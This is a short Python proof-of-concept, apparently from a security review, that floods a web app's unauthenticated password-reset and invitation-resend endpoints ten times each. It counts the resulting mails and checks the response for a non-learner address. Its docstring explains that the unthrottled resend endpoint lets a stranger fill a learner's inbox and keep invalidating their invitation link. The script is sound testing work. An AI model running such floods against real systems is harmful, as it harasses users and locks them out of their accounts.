"""Both unauthenticated mail endpoints, ten times each, and what arrived.

    python3 abuse.py

`/wachtwoord-vergeten` is throttled by `config/auth.php` (60 seconds per address), so ten
posts produce at most a couple of mails. `/uitnodiging/opnieuw` has no throttle, and each
post both sends a mail and rotates the invitation token, which is the one that stings: a
stranger can keep a learner's live link dead and fill their inbox.
"""
from lib import Client, mails

TARGET = "daan@example.com"


def count(address: str, subject: str) -> int:
    return len([m for m in mails(address) if subject in (m.get("Subject") or "")])


def flood(client: Client, path: str, token_from: str, address: str, times: int = 10) -> list[int]:
    return [client.post(path, {"email": address}, token_from=token_from).status_code for _ in range(times)]


def main() -> None:
    print("== invitation resend")
    print("mails before:", count(TARGET, "Uitnodiging"))
    client = Client()
    print("10 posts:", flood(client, "/uitnodiging/opnieuw", "/login", TARGET))
    print("mails after:", count(TARGET, "Uitnodiging"))

    print("== password reset, the same ten posts")
    print("mails before:", len(mails(TARGET)))
    client = Client()
    print("10 posts:", flood(client, "/wachtwoord-vergeten", "/wachtwoord-vergeten", TARGET))
    print("mails after:", len(mails(TARGET)))

    print("== the answer for an address that is not a learner")
    response = client.post("/uitnodiging/opnieuw", {"email": "nobody@example.com"}, token_from="/login")
    print(response.status_code, response.headers.get("Location"))
    print("mails for nobody@example.com:", len(mails("nobody@example.com")))


if __name__ == "__main__":
    main()
